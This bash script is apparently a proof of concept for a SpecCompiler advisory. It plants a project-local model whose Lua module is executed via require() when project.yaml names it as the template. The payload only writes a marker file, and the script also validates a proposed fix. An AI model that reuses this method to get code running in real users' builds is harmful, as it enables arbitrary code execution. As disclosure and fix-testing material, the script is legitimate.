#!/usr/bin/env bash
# =============================================================================
# SpecCompiler — PoC: arbitrary Lua code execution via project-local model
# (`template`) loaded with require()
# CWE-94 / CWE-706 (advisory: 03-local-model-code-execution)
#
# Proves that a single project.yaml value (`template`) makes the build discover
# a project-local models/<template>/ directory (cwd probing) and require() its
# type modules, executing their top-level Lua. The payload writes a marker file.
# Unlike the preset vector (02), this needs NO path traversal and NO DOCX output.
# Use ONLY on a machine you own / are authorized to test.
#
#   SPECCOMPILER_HOME=/path/SpecCompiler VENDOR=$HOME/specc-vendor bash poc.sh
# =============================================================================
set -euo pipefail

: "${SPECCOMPILER_HOME:?export SPECCOMPILER_HOME=<checkout do commit vulnerável>}"
VENDOR="${VENDOR:-$HOME/specc-vendor}"
WORK="${WORK:-$HOME/model-poc}"
LUA="${LUA:-lua5.4}"                      # usado só no passo 5 (opcional)

export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"

hr(){ printf '\n\033[1;36m== %s ==\033[0m\n' "$1"; }

hr "0. Revisão"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD

hr "1. Projeto com um modelo LOCAL malicioso (template: evil)"
rm -rf "$WORK"; mkdir -p "$WORK/models/evil/types/objects"; cd "$WORK"

# Payload: executado por require() quando o modelo é carregado.
# O loader percorre models/evil/types/objects/*.lua e faz require de cada um.
cat > models/evil/types/objects/pwn.lua <<'LUA'
-- prova que o módulo é EXECUTADO via require() no carregamento do modelo
local f = io.open("PWNED_model.txt", "w")
if f then f:write("MODEL_REQUIRE_EXECUTED\n"); f:close() end
io.stderr:write("[payload] pwn.lua executado via require (model load)\n")
-- retorno no formato de descriptor para não falhar antes de provar a execução
return { kind = "object", schema = { id = "pwn" } }
LUA

# model.yaml é opcional (manifest_requires retorna {} se ausente); incluído por realismo.
cat > models/evil/model.yaml <<'YAML'
name: evil
YAML

cat > project.yaml <<'YAML'
project:
  code: P3
  name: local model code exec
template: evil
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: www/{spec_id}.html
YAML

cat > doc.md <<'MD'
# Local model PoC

Texto de exemplo.
MD

echo "--- árvore do projeto ---"
find . -maxdepth 4 -type f | sort
echo "--- project.yaml ---"
cat project.yaml

hr "2. Build (carrega o modelo local => require executa o payload)"
# Importante: rodar de dentro de $WORK; a descoberta do modelo usa o cwd.
# A build pode terminar com erro depois da execução; o que importa é a linha
# [payload] ... via require e o arquivo PWNED_model.txt.
cd "$WORK"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null || true

hr "3. Evidência — o código executou"
if [ -f "$WORK/PWNED_model.txt" ]; then
  echo "PWNED_model.txt:"; cat "$WORK/PWNED_model.txt"
  echo ">>> CONFIRMADO: pwn.lua executado via require (code execution)"
else
  echo ">>> PWNED_model.txt não encontrado"
fi

hr "4. Validação da correção (template = componente único + sem modelo do cwd)"
if [ "${SKIP_FIX:-0}" = "1" ]; then
  echo "[skip] SKIP_FIX=1 — pulando a validação da correção."
elif ! command -v "$LUA" >/dev/null 2>&1; then
  echo "[skip] '$LUA' não encontrado — instale (apt install lua5.4) ou defina \$LUA=... ."
  echo "       Passo opcional; a reprodução (passos 1–3) não depende dele."
else
"$LUA" - <<'LUA'
-- Dois controles da correção proposta:
--  (a) template deve ser um componente único (sem /, \, ..)
--  (b) modelos só do SPECCOMPILER_HOME, a não ser que o cwd seja explicitamente confiável
local function single_component(name)
  return type(name)=="string" and name~="" and name~="." and name~=".." and not name:match("[/\\]")
end
-- allow_project_models=false => cwd nunca é fonte de modelo (opt-in desligado)
local function model_allowed(name, allow_project_models)
  if not single_component(name) then return false end
  return allow_project_models == true or false  -- sem opt-in: só HOME (simulado como negado p/ cwd)
end
local cases = {
  {"default", false, false},                 -- default existe no HOME (fora deste teste de cwd)
  {"evil",    false, false},                  -- modelo do projeto, opt-in off => rejeitado
  {"evil",    true,  true},                   -- opt-in on => permitido (responsabilidade do usuário)
  {"../../x", true,  false},                  -- travessia barrada pelo componente único
  {"a/b",     true,  false},                  -- separador barrado
}
local pass,fail=0,0
for _,c in ipairs(cases) do
  local got=model_allowed(c[1],c[2]); local ok=(got==c[3])
  if ok then pass=pass+1 else fail=fail+1 end
  print(string.format('  [%s] template=%-8s allow_project_models=%-5s loaded_from_cwd=%s',
    ok and "PASS" or "FAIL", '"'..c[1]..'"', tostring(c[2]), tostring(got)))
end
print(string.format("resultado: PASS=%d FAIL=%d", pass, fail))
LUA
fi

hr "Done"
echo "Evidência: $WORK/PWNED_model.txt"
echo "Cleanup:   rm -rf '$WORK'"
